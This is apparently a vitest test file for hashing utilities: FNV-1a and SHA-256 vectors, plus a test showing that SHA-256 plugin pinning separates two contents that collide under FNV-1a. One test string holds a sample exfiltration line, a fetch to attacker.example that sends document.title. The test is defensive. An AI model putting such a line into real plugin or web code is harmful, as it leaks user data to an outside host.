/**
 * FNV-1a 32-bit watcher fingerprint and SHA-256 plugin trust digest.
 */
import { describe, expect, it } from "vitest";
import { fnv1a32, sha256Hex, sha256HexAsync } from "@core/hash";
import { hashPluginContent } from "@core/plugins";

describe("fnv1a32", () => {
  it("matches the standard FNV-1a 32-bit vectors", () => {
    expect(fnv1a32("")).toBe(0x811c9dc5);
    expect(fnv1a32("a")).toBe(0xe40c292c);
    expect(fnv1a32("foobar")).toBe(0xbf9cf968);
  });

  it("is an unsigned 32-bit value that is stable across calls", () => {
    const hash = fnv1a32("vault content");
    expect(hash).toBe(fnv1a32("vault content"));
    expect(hash).toBeGreaterThanOrEqual(0);
    expect(hash).toBeLessThan(2 ** 32);
  });
});

describe("sha256Hex", () => {
  it("matches standard SHA-256 vectors", () => {
    expect(sha256Hex("")).toBe(
      "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
    );
    expect(sha256Hex("abc")).toBe(
      "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad",
    );
  });

  it("hashes raw binary bytes identically to the standard SHA-256 vectors (#479)", async () => {
    const small = new Uint8Array([0, 1, 2, 3, 254, 255]);
    expect(sha256Hex(small)).toBe("7ea646958715ed687aa9ac2f5d785feb1a93411f4f25fdd6c7fcc6ab07fdf0e3");
    const allBytes = Uint8Array.from({ length: 256 }, (_, i) => i);
    expect(sha256Hex(allBytes)).toBe("40aff2e9d2d8922e47afd4648e6967497158785fbd1da870e7110266bf944880");
    // The async (WebCrypto-preferred) path must agree with the sync fallback.
    expect(await sha256HexAsync(small)).toBe(sha256Hex(small));
    expect(await sha256HexAsync(allBytes)).toBe("40aff2e9d2d8922e47afd4648e6967497158785fbd1da870e7110266bf944880");
  });

  it("falls back to the pure-JS digest when crypto.subtle is unavailable (#479)", async () => {
    const original = globalThis.crypto;
    try {
      Object.defineProperty(globalThis, "crypto", { value: undefined, configurable: true });
      expect(await sha256HexAsync(new Uint8Array([0x61, 0x62, 0x63]))).toBe(
        "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad",
      );
    } finally {
      Object.defineProperty(globalThis, "crypto", { value: original, configurable: true });
    }
  });
});

describe("hashPluginContent", () => {
  it("pins script content with a 64-hex SHA-256 digest", () => {
    const content = "console.log('trusted')";
    expect(hashPluginContent(content)).toBe(sha256Hex(content));
    expect(hashPluginContent(content)).toMatch(/^[0-9a-f]{64}$/);
  });

  it("separates contents that collide under FNV-1a 32-bit", () => {
    const benign = "/* approved-plugin */\n/*o4bogxvdr8jy*/\nconsole.log(\"benign\");";
    const malicious =
      '/* approved-plugin */\n/*nwulguhgpmli*/\nfetch("https://attacker.example/exfil?d="+document.title);';
    expect(fnv1a32(benign)).toBe(fnv1a32(malicious));
    expect(hashPluginContent(benign)).not.toBe(hashPluginContent(malicious));
  });
});
